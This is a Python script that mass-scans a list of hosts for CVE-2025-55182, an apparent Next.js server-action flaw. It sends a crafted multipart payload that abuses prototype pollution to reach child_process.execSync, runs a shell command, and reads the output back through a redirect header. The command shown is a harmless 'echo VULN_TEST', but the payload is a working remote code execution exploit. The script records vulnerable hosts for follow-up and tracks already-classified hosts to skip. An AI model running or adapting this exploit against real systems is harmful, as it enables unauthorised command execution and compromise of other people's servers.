import argparse
import asyncio
import base64
import json
import re
import aiohttp
from urllib.parse import unquote
from pathlib import Path


TRASH_FILE = Path("files/trash.txt")


def normalize(line: str) -> str | None:
    s = line.strip()
    if not s or s.startswith("#"):
        return None
    if not s.startswith(("http://", "https://")):
        s = "http://" + s
    return s


def load_trash_hosts():
    """Load hosts that should be skipped in future scans."""
    if not TRASH_FILE.exists():
        TRASH_FILE.parent.mkdir(parents=True, exist_ok=True)
        TRASH_FILE.touch()
        return set()

    trash = set()
    with open(TRASH_FILE, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            host = normalize(line)
            if host:
                trash.add(host)
    return trash


def add_to_trash(url):
    """Append a URL to the trash file."""
    TRASH_FILE.parent.mkdir(parents=True, exist_ok=True)
    with open(TRASH_FILE, "a", encoding="utf-8") as f:
        f.write(url + "\n")


def extract_result(headers, text):
    """Extract command output from response headers or the RSC payload."""
    # Check redirect-related response headers.
    for header_name in ["X-Action-Redirect", "Location"]:
        header_value = headers.get(header_name, "")
        if header_value:
            match = re.search(r"\?a=([^&;\s]+)", header_value)
            if match:
                return unquote(match.group(1))

    # Fall back to the response body (RSC payload).
    for line in text.split("\n"):
        if line.startswith("0:"):
            match = re.search(r'"a":"([^"]*)"', line)
            if match:
                return match.group(1)

    return None


async def check_target(session, target, sem, body, headers):
    async with sem:
        try:
            async with session.post(
                target,
                data=body.encode("utf-8"),
                headers=headers,
                ssl=False,
                allow_redirects=False,
            ) as resp:
                text = await resp.text(errors="replace")

                # Extract and decode the command result.
                result = extract_result(resp.headers, text)

                if result:
                    try:
                        decoded = base64.b64decode(result).decode(
                            "utf-8", errors="ignore"
                        )
                        # Confirm that the harmless test marker is present.
                        if "VULN_TEST" in decoded:
                            return "vulnerable", resp.status, target, decoded.strip()
                    except:
                        pass

                return "not_vuln", resp.status, target, None

        except asyncio.TimeoutError:
            return "timeout", 0, target, None
        except aiohttp.ClientConnectorError:
            return "error", 0, target, None
        except Exception:
            return "error", 0, target, None


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-f", "--file", required=True, help="File with targets")
    ap.add_argument("-c", "--concurrency", type=int, default=50)
    ap.add_argument("-t", "--timeout", type=float, default=30.0)
    ap.add_argument(
        "--skip-trash",
        action="store_true",
        default=True,
        help="Skip hosts from trash.txt (default: True)",
    )
    ap.add_argument(
        "--clear-trash", action="store_true", help="Clear trash.txt before scanning"
    )
    args = ap.parse_args()

    # Clear the skip list when requested.
    if args.clear_trash and TRASH_FILE.exists():
        TRASH_FILE.unlink()
        print("[*] Cleared trash.txt")

    # Load hosts that were already classified.
    trash_hosts = load_trash_hosts() if args.skip_trash else set()
    if trash_hosts:
        print(f"[*] Loaded {len(trash_hosts)} trash hosts (will skip)")

    # Load and normalize targets.
    targets = []
    skipped = 0
    with open(args.file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            u = normalize(line)
            if u:
                if u in trash_hosts:
                    skipped += 1
                else:
                    targets.append(u)

    print(f"[*] Loaded {len(targets)} targets (skipped {skipped} trash)")
    print(f"[*] Testing for CVE-2025-55182...")
    print()

    if not targets:
        print("[!] No targets to scan (all in trash)")
        return

    sem = asyncio.Semaphore(args.concurrency)
    timeout = aiohttp.ClientTimeout(total=args.timeout)
    connector = aiohttp.TCPConnector(limit=args.concurrency)

    # Build a payload that only prints a fixed test marker.
    command = "echo VULN_TEST"
    cmd_b64 = base64.b64encode(command.encode()).decode()
    wrapped = f"echo {cmd_b64} | base64 -d | sh 2>&1 | base64 -w 0"

    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{wrapped}').toString().trim();"
        f";throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = json.dumps(
        {
            "then": "$1:__proto__:then",
            "status": "resolved_model",
            "reason": -1,
            "value": '{"then":"$B1337"}',
            "_response": {
                "_prefix": prefix,
                "_chunks": "$Q2",
                "_formData": {"get": "$1:constructor:constructor"},
            },
        }
    )

    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    body = (
        f"{boundary}\r\n"
        f'Content-Disposition: form-data; name="0"\r\n\r\n'
        f"{part0}\r\n"
        f"{boundary}\r\n"
        f'Content-Disposition: form-data; name="1"\r\n\r\n'
        f'"$@0"\r\n'
        f"{boundary}\r\n"
        f'Content-Disposition: form-data; name="2"\r\n\r\n'
        f"[]\r\n"
        f"{boundary}\r\n"
        f'Content-Disposition: form-data; name="3"\r\n\r\n'
        f'{{""\u0024\u0024":{{}}}}\r\n'
        f"{boundary}--"
    )

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
        "Next-Action": "x",
    }

    counts = {}
    vulnerable = []
    new_trash = []

    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        tasks = [check_target(session, u, sem, body, headers) for u in targets]
        for coro in asyncio.as_completed(tasks):
            status, code, url, output = await coro
            counts[status] = counts.get(status, 0) + 1

            if status == "vulnerable":
                print(f"[VULN] {url}")
                vulnerable.append(url)
            else:
                # Skip unsuccessful targets in future runs.
                if status in ("timeout", "error", "not_vuln"):
                    new_trash.append(url)
                    print(f"[{status.upper()}] {url} → trash")
                else:
                    print(f"[{status}] {code} {url}")

    # Persist newly classified hosts.
    if new_trash:
        for url in new_trash:
            add_to_trash(url)
        print(f"\n[+] Added {len(new_trash)} hosts to trash.txt")

    print(f"\n{'='*80}")
    print(
        f"Scanned={len(targets)} | "
        f"VULNERABLE={counts.get('vulnerable', 0)} | "
        f"Not vulnerable={counts.get('not_vuln', 0)} | "
        f"Timeout={counts.get('timeout', 0)} | "
        f"Error={counts.get('error', 0)} | "
        f"Skipped={skipped}"
    )

    if vulnerable:
        print(f"\n[!] Found {len(vulnerable)} vulnerable target(s):")
        for v in vulnerable:
            print(f"  - {v}")

        # Save vulnerable targets for follow-up validation.
        with open("files/vulnerable.txt", "w") as f:
            f.write("\n".join(vulnerable))
        print(f"\n[+] Saved to vulnerable.txt")


if __name__ == "__main__":
    asyncio.run(main())
